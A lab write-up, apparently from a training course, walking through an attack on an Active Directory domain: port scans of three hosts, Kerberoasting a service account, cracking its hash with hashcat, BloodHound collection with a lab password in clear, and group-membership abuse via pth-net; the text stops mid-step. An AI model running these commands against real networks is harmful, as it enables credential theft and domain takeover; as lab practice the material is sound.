---
description: OSCP-LK2
cover: ../.gitbook/assets/messenger-cover.png
coverY: 0
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - active-directory
  - chisel
  - kerberoasting
  - generic-write
  - dcsync
---

# Messenger

{% embed url="https://www.hacksmarter.org/courses/ff745240-1b1d-46fe-996a-0a567474fd15/take" %}

## Enumeration

## Rustscan

### **DC01**

```
rustscan -a 10.1.245.129 -- -sCV
```

```
└─# rustscan -a 10.1.245.129 -- -sCV
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Open ports, closed hearts.

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.245.129:135
Open 10.1.245.129:139
Open 10.1.245.129:389
Open 10.1.245.129:445
Open 10.1.245.129:464
Open 10.1.245.129:53
Open 10.1.245.129:88
Open 10.1.245.129:593
Open 10.1.245.129:636
Open 10.1.245.129:3269
Open 10.1.245.129:3389
Open 10.1.245.129:3268
Open 10.1.245.129:5985
Open 10.1.245.129:9389
Open 10.1.245.129:49664
Open 10.1.245.129:49667
Open 10.1.245.129:49669
Open 10.1.245.129:49674
Open 10.1.245.129:49690
Open 10.1.245.129:63526
Open 10.1.245.129:63537
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -oA Nmap/Scan-10.1.245.129" on ip 10.1.245.129
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-20 23:09 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 23:09
Completed NSE at 23:09, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 23:09
Completed NSE at 23:09, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 23:09
Completed NSE at 23:09, 0.00s elapsed
Initiating Ping Scan at 23:09
Scanning 10.1.245.129 [4 ports]
Completed Ping Scan at 23:09, 0.40s elapsed (1 total hosts)
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 23:09
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 23:09, 0.50s elapsed
Initiating SYN Stealth Scan at 23:09
Scanning 10.1.245.129 [21 ports]
Discovered open port 139/tcp on 10.1.245.129
Discovered open port 53/tcp on 10.1.245.129
Discovered open port 3389/tcp on 10.1.245.129
Discovered open port 445/tcp on 10.1.245.129
Discovered open port 49669/tcp on 10.1.245.129
Discovered open port 88/tcp on 10.1.245.129
Discovered open port 135/tcp on 10.1.245.129
Discovered open port 49674/tcp on 10.1.245.129
Discovered open port 63526/tcp on 10.1.245.129
Discovered open port 5985/tcp on 10.1.245.129
Discovered open port 3269/tcp on 10.1.245.129
Discovered open port 389/tcp on 10.1.245.129
Discovered open port 49690/tcp on 10.1.245.129
Discovered open port 49664/tcp on 10.1.245.129
Discovered open port 63537/tcp on 10.1.245.129
Discovered open port 593/tcp on 10.1.245.129
Discovered open port 464/tcp on 10.1.245.129
Discovered open port 3268/tcp on 10.1.245.129
Discovered open port 636/tcp on 10.1.245.129
Discovered open port 9389/tcp on 10.1.245.129
Discovered open port 49667/tcp on 10.1.245.129
Completed SYN Stealth Scan at 23:09, 0.76s elapsed (21 total ports)
Initiating Service scan at 23:09
Scanning 21 services on 10.1.245.129
Completed Service scan at 23:10, 69.01s elapsed (21 services on 1 host)
NSE: Script scanning 10.1.245.129.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 23:10
Completed NSE at 23:10, 21.77s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 23:10
NSE Timing: About 95.24% done; ETC: 23:11 (0:00:01 remaining)
Completed NSE at 23:11, 50.75s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 23:11
Completed NSE at 23:11, 0.00s elapsed
Nmap scan report for 10.1.245.129
Host is up, received echo-reply ttl 126 (0.37s latency).
Scanned at 2026-12-20 23:09:25 IST for 142s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
| dns-nsid:
|_  NSID:  ()
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-20 17:39:34Z)
135/tcp   open  msrpc?        syn-ack ttl 126
139/tcp   open  netbios-ssn?  syn-ack ttl 126
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: sern.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: sern.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-12-20T17:40:57+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC01.sern.local
| Issuer: commonName=DC01.sern.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-12T15:53:54
| Not valid after:  2027-04-13T15:53:54
| MD5:     49cf 0848 9164 092a 7a23 945e 8b1c d130
| SHA-1:   7cca 3bb9 cf7a ed26 410c 74c9 d181 97b8 409f 03e7
| SHA-256: c233 fce1 232d be2e 9ead 971c 17dc 998a 85ff 43f7 aaa7 12ae bcb3 f24d aafc bca0
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQIi0xULH6zK9DijdLkuF8TTANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9EQzAxLnNlcm4ubG9jYWwwHhcNMjYxMDEyMTU1MzU0WhcNMjcw
| NDEzMTU1MzU0WjAaMRgwFgYDVQQDEw9EQzAxLnNlcm4ubG9jYWwwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQC20hunIgxwOJaC6lItUVbsCPz1LkvY+kKD
| 2OOW102rpBSqUtgCP4eoApThY0vShGd4Yp9rIfvZ15w0YLjbW70grmxDCbvlqPCe
| IXSgKufZMdDXDU33kqwTOF1ZVTr/F9wX++NNywrFHip2lw2ekVgyWaGPTEOEk4xZ
| H4yU2HsOJoPOnVfmmLXiDwilIKuhiX/a3z5ihtrDo0gYfsrAE2/TY/G+21oat+m6
| 7iQK4mbbeTa68tqRKdN/5R6cDgSPtAzpG1Ofdgi/A3rukcUdoV/xubv63T1k246v
| 0UlGz6RinTCGfi0FxzqSsdbcsMbpPfwwDhIM1+NaU0lf83lJa6LNAgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAE9oEZzfGaA6G6U12mCCdP95OdJcCzCA9paj44C8wrabt2cM5FixuCWoZ
| 38BzTtcN3iazliR/aDZqnQEOjgEYhlUR1GbX/Tfs0f3rj0tHUpdglVABCM0sQC4I
| 2gVrHxTaHsrtWqRdtM+LDDku1oTIZ3O4mwU4ffzoUnPekQwMOPu1+w1A08jScI6e
| O7jTRSjhlevC/+UG6NuGZhl0znhh1zilmeAOU0Hw3Prn+0uE1r+yITmeYB5coFHw
| muorDm8dpHEjjtmpBgaDG+n+1rWR7PYpR2Gcf2JxrOgGQc/z2yEhPTN+J9IOb0yB
| Vnhl6RVv3jt4s7UEP7mkIUbKuOCoBw==
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49674/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49690/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
63526/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
63537/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port139-TCP:V=7.993%I=7%D=12/20%Time=6B2812D6%P=x86_64-pc-linux-gnu%r(G
SF:etRequest,5,"\x83\0\0\x01\x8f");
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 57969/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 39873/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 6275/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 43175/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: 0s, deviation: 0s, median: -1s
| smb2-time:
|   date: 2026-12-20T17:40:40
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

### **FILESRV01**

```
rustscan -a 10.1.164.121 -- -sCV
```

```
└─# rustscan -a 10.1.164.121 -- -sCV
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports like it's my full-time job. Wait, it is.

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.164.121:139
Open 10.1.164.121:135
Open 10.1.164.121:445
Open 10.1.164.121:3389
Open 10.1.164.121:5985
Open 10.1.164.121:49668
Open 10.1.164.121:49669
Open 10.1.164.121:49670
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -oA Nmap/Scan-10.1.164.121 -Pn" on ip 10.1.164.121
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-20 22:52 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 22:52
Completed NSE at 22:52, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 22:52
Completed NSE at 22:52, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 22:52
Completed NSE at 22:52, 0.00s elapsed
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 22:52
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 22:52, 0.50s elapsed
Initiating SYN Stealth Scan at 22:52
Scanning 10.1.164.121 [8 ports]
Discovered open port 139/tcp on 10.1.164.121
Discovered open port 445/tcp on 10.1.164.121
Discovered open port 3389/tcp on 10.1.164.121
Discovered open port 135/tcp on 10.1.164.121
Discovered open port 49668/tcp on 10.1.164.121
Discovered open port 49670/tcp on 10.1.164.121
Discovered open port 49669/tcp on 10.1.164.121
Discovered open port 5985/tcp on 10.1.164.121
Completed SYN Stealth Scan at 22:52, 0.39s elapsed (8 total ports)
Initiating Service scan at 22:52
Scanning 8 services on 10.1.164.121
Service scan Timing: About 62.50% done; ETC: 22:54 (0:00:31 remaining)
Completed Service scan at 22:53, 62.09s elapsed (8 services on 1 host)
NSE: Script scanning 10.1.164.121.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 22:53
Completed NSE at 22:54, 20.63s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 22:54
Completed NSE at 22:54, 2.01s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 22:54
Completed NSE at 22:54, 0.00s elapsed
Nmap scan report for 10.1.164.121
Host is up, received user-set (0.38s latency).
Scanned at 2026-12-20 22:52:42 IST for 86s

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-12-20T17:24:04+00:00; -2s from scanner time.
| ssl-cert: Subject: commonName=FILESRV01.sern.local
| Issuer: commonName=FILESRV01.sern.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-12T16:45:11
| Not valid after:  2027-04-13T16:45:11
| MD5:     eae5 12f9 955d 1e07 8406 e09f e298 045a
| SHA-1:   ac8e 6a72 3d62 7449 baae b2cb c96f f1d3 a8d6 7274
| SHA-256: 67f9 844f 21e2 7141 ee4a 0b10 cd09 cd7c 9a01 6e9d 1f33 9b57 4dfb 4a20 7969 3ba7
| -----BEGIN CERTIFICATE-----
| MIIC7DCCAdSgAwIBAgIQU/GvpNfvsI1ORo6L1kRAUDANBgkqhkiG9w0BAQsFADAf
| MR0wGwYDVQQDExRGSUxFU1JWMDEuc2Vybi5sb2NhbDAeFw0yNjEwMTIxNjQ1MTFa
| Fw0yNzA0MTMxNjQ1MTFaMB8xHTAbBgNVBAMTFEZJTEVTUlYwMS5zZXJuLmxvY2Fs
| MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA4FgOQxYAPYnotZaclumq
| SIYNzbiUooG3qwYBOom8AdwgmL2inJBxqjr0So8XBNoRkQ2DRUXCLR5kWd5eV8+m
| M5nEH7A8ibHzxku1utyenHE5e2Z2CP38a4wX97UdOV9Hb6EBG5JF7BzmxUWM5zFN
| plEQvC4M48A4RJDWs77RvlgZkY4R5CkJCZOdp69vHZr7WPcA21h03ecGYeFYx4D9
| TFkcutY3CQ81LyM2Lwx7l7z+dqbYpSGcpJowjAvZMqTsX0rSSymrJP4YAyymSRaA
| M7Etjfmyv/rJrKv81vFO1kjrzLqEQ7cZ7NqqtT1GPffTh3ScxfKoL0pFXI/cLE14
| wQIDAQABoyQwIjATBgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJ
| KoZIhvcNAQELBQADggEBALpMeVWG1+E8hS1rRdLQcFQDRosJ3WBJvEpjNUbOAa4+
| UgZ31d9vGkvcsFe5WI+rtH6fACLVf//rAbViIr9rN6jDy5GyIjaowSsd0cm042Y0
| lLZKIi78/HU62cKlOeZG2Lz1O3WNYpNaxJ0hTrcLPQZ9haFcHgrIs5qH/3KvXfzN
| BQmjKmTEA2BYH/6+SGbSbrETTdhPgwb2KQSghindK5XZd+sJJHyUwwzWz495PtFc
| M1tZERDVIQkWVDZyzWKbkZh9g4ICkiUYRYw+bN3Q/r8gr4j+DvzXJMNXyJI/phBo
| GtDUxNPsZOZhPd+JNQ3ygzuHEup36ZlEmLM5MB4iTHU=
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-20T17:23:45
|_  start_date: N/A
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 51564/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 23933/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 39167/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 31517/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
|_clock-skew: mean: -2s, deviation: 0s, median: -2s
```

### **MSGSRV01**

```
rustscan -a 10.1.242.195 -- -sCV
```

```
└─# rustscan -a 10.1.242.195 -- -sCV
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
You miss 100% of the ports you don't scan. - RustScan

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.242.195:139
Open 10.1.242.195:445
Open 10.1.242.195:3389
Open 10.1.242.195:5985
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -oA Nmap/Scan-10.1.242.195" on ip 10.1.242.195
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-20 22:45 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 22:45
Completed NSE at 22:45, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 22:45
Completed NSE at 22:45, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 22:45
Completed NSE at 22:45, 0.00s elapsed
Initiating Ping Scan at 22:45
Scanning 10.1.242.195 [4 ports]
Completed Ping Scan at 22:45, 0.42s elapsed (1 total hosts)
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 22:45
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 22:45, 0.50s elapsed
Initiating SYN Stealth Scan at 22:45
Scanning 10.1.242.195 [4 ports]
Discovered open port 3389/tcp on 10.1.242.195
Discovered open port 445/tcp on 10.1.242.195
Discovered open port 139/tcp on 10.1.242.195
Discovered open port 5985/tcp on 10.1.242.195
Completed SYN Stealth Scan at 22:45, 0.50s elapsed (4 total ports)
Initiating Service scan at 22:45
Scanning 4 services on 10.1.242.195
Completed Service scan at 22:46, 48.51s elapsed (4 services on 1 host)
NSE: Script scanning 10.1.242.195.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 22:46
Completed NSE at 22:47, 20.17s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 22:47
Completed NSE at 22:47, 2.07s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 22:47
Completed NSE at 22:47, 0.00s elapsed
Nmap scan report for 10.1.242.195
Host is up, received echo-reply ttl 126 (0.44s latency).
Scanned at 2026-12-20 22:45:55 IST for 71s

PORT     STATE SERVICE       REASON          VERSION
139/tcp  open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds? syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=MSGSRV01.sern.local
| Issuer: commonName=MSGSRV01.sern.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-10-12T18:57:57
| Not valid after:  2027-04-13T18:57:57
| MD5:     87cb b80b 126d 3a65 fc95 4fdd 9f46 d815
| SHA-1:   98b7 a94a 8e69 d794 dbbe 6d27 9795 058e 8289 6cb2
| SHA-256: 9f7f ce26 9c26 e33f 745d 4ead 8c04 d76b ecbe e3b0 9c1c ac55 69ed 7f28 0f4b a7be
| -----BEGIN CERTIFICATE-----
| MIIC6jCCAdKgAwIBAgIQXEHe2mNNFoBDTzJ3F9uv9TANBgkqhkiG9w0BAQsFADAe
| MRwwGgYDVQQDExNNU0dTUlYwMS5zZXJuLmxvY2FsMB4XDTI2MTAxMjE4NTc1N1oX
| DTI3MDQxMzE4NTc1N1owHjEcMBoGA1UEAxMTTVNHU1JWMDEuc2Vybi5sb2NhbDCC
| ASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBAPcujZa4/wcBwR7Q6g8sKgeq
| A6qPHwgwn7qCDOQyGDyjSXZpfeUaH3q90Lu7U5BPMltdik0+lKg2lKbyzGVyRDcy
| FrBsOKGA9pzLFCR33Zsjet2kmuUIJYy3dt8DzfULO7XK3otAtLuFtDiDiLAovGk/
| 2ZtjlDoanB6zKGdAV2da3sfq6+1OsdJFuxoqtBQU6XfqhXYlVEWSKQFRDROMNenG
| ZsZC+7im8o4IU0UTzyrjnkGRCoUK42JQs3hIkuB82kgsGdMfTAMGesmQM25HcDUr
| Ny8ZrN/KdWi2xcXpBBgj7Xj4klNDgRcFckNlHykfEh0A9Wzm3fg3iRcqjVMNqREC
| AwEAAaMkMCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqG
| SIb3DQEBCwUAA4IBAQAybrAkSsestkBr38vz1EphF6X1BWTZ71HnBO/Y3cksCc/S
| 6DwPDgHjVZTaNOz6lu5NoCQJlmK8AOq/YblY2a2lF2mI5LNdQyLiR8YqErlwPK4g
| BLLFUTf/WBJXPsmkQ+uWuTT+bPfR36AyX+dPVqHQQsXV9+JkZdnUmKkfOluNmZdr
| 0QhyWs8vgBPvbWjUXiBzFeIBX4HKkkl52K28Dr7AN2fu3Y1yRSOGDtb/ELR5efoO
| jqgDWDDQfk6mi0I957jYlJBgLslUJfSyCAS/F25ZgWMG1LNpmiapShHu03/B3KuB
| d+0YuvDPSequRIl5R/k+0M/kYA/FLJmGnLYXOtcb
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-20T17:17:04+00:00; -1s from scanner time.
5985/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 44530/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 11498/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 32295/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 59893/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-time:
|   date: 2026-12-20T17:16:49
|_  start_date: N/A
```

## Kerberos

### Kerberoasting

```
impacket-GetUserSPNs sern.local/kyoma:'FutureGadget17' -dc-ip 10.1.245.129 -request
```

```
└─# impacket-GetUserSPNs sern.local/kyoma:'FutureGadget17' -dc-ip 10.1.245.129 -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

ServicePrincipalName     Name        MemberOf  PasswordLastSet             LastLogon                   Delegation
-----------------------  ----------  --------  --------------------------  --------------------------  ----------
LegacyBackup/sern.local  svc_backup            2026-10-07 20:00:57.038014  2026-10-10 01:50:09.637485

[-] CCache file is not found. Skipping...
$krb5tgs$23$*svc_backup$SERN.LOCAL$sern.local/svc_backup*<REDACTED>
```

#### Cracking

```
hashcat krb.hash -m 13100 /usr/share/wordlists/rockyou.txt
```

```
└─# hashcat krb.hash -m 13100 /usr/share/wordlists/rockyou.txt
hashcat (v8.1.0) starting

nvmlDeviceGetFanSpeed(): Not Supported

CUDA API (CUDA 13.2)
====================
* Device #01: NVIDIA GeForce RTX 5060 Laptop GPU, 6944/7702 MB, 26MCU

OpenCL API (OpenCL 3.0 CUDA 13.2.88)
====================================
- Platform #01: NVIDIA CUDA [NVIDIA Corporation]
  * Device #02: NVIDIA GeForce RTX 5060 Laptop GPU, skipped

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG)
===================================================================================================================
- Platform #02: Portable Computing Language [The pocl project]
  * Device #03: cpu-skylake-avx512-AMD Ryzen 9 8940HX with Radeon Graphics, skipped

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 13 bits, 8192 entries, 0x00001fff mask, 32768 bytes
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Cracked hashes are saved to the potfile /root/.local/share/hashcat/hashcat.potfile

Host memory allocated for this attack: 950 MB (9985 MB free)

$krb5tgs$23$*svc_backup$SERN.LOCAL$sern.local/svc_backup*<REDACTED>:<REDACTED>

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*svc_backup$SERN.LOCAL$sern.local/svc_b...3b4e62
Time.Started.....: Sun Dec 20 22:46:47 2026 (0 secs)
Time.Estimated...: Sun Dec 20 22:46:47 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 39036.9 kH/s (1.23ms) @ Accel:1023 Loops:1 Thr:32 Vec:1
Recovered........: 1/1 (100.00%) Digests, 1 (100.00%) new
Progress.........: 7660224/14344392 (53.40%)
Rejected.........: 0/7660224 (0.00%)
Restore.Point....: 6809088/14344392 (47.47%)
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: juridah -> hazell11
Hardware.Mon.#01.: Temp: 53c Util: 14% Core:2032MHz Mem:12001MHz Bus:8x5

Started: Sun Dec 20 22:46:39 2026
Stopped: Sun Dec 20 22:46:47 2026
```

## Bloodhound

```
nxc ldap 10.1.245.129 -u svc_backup -p 'ibm.2000' --bloodhound -c all -d sern.local --dns-server 10.1.245.129
```

```
└─# nxc ldap 10.1.245.129 -u svc_backup -p 'ibm.2000' --bloodhound -c all -d sern.local --dns-server 10.1.245.129
LDAP        10.1.245.129    389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:sern.local) (signing:None) (channel binding:No TLS cert)
LDAP        10.1.245.129    389    DC01             [+] sern.local\svc_backup:ibm.2000
LDAP        10.1.245.129    389    DC01             Resolved collection methods: session, dcom, rdp, container, acl, localadmin, objectprops, group, trusts, psremote
[23:03:31] ERROR    Unhandled exception in computer DC01.sern.local processing: Error occurs while reading from remote(104)                   computers.py:268
LDAP        10.1.245.129    389    DC01             Done in 2M 4S
LDAP        10.1.245.129    389    DC01             Compressing output into /root/.nxc/logs/DC01_10.1.245.129_2026-12-20_230123_bloodhound.zip
```

## Access as nae

* We see the outbound control list for the user `svc_backup`

![svc\_backup hash addself,genewrite perms on the group file management](<../.gitbook/assets/image (13).png>)

* We see that we add ourself to the group `file management`
* I used `pth-net` to add `svc_backup` to `file management`

```
pth-net rpc group addmem "FILE MANAGEMENT" "svc_backup" -U 'sern.local/svc_backup%<REDACTED>' -S 10.1.245.129
```

```
└─# pth-net rpc group addmem "FILE MANAGEMENT" "svc_backup" -U 'sern.local/svc_backup%<REDACTED>' -S 10.1.245.129
E_md4hash wrapper called.
```

```
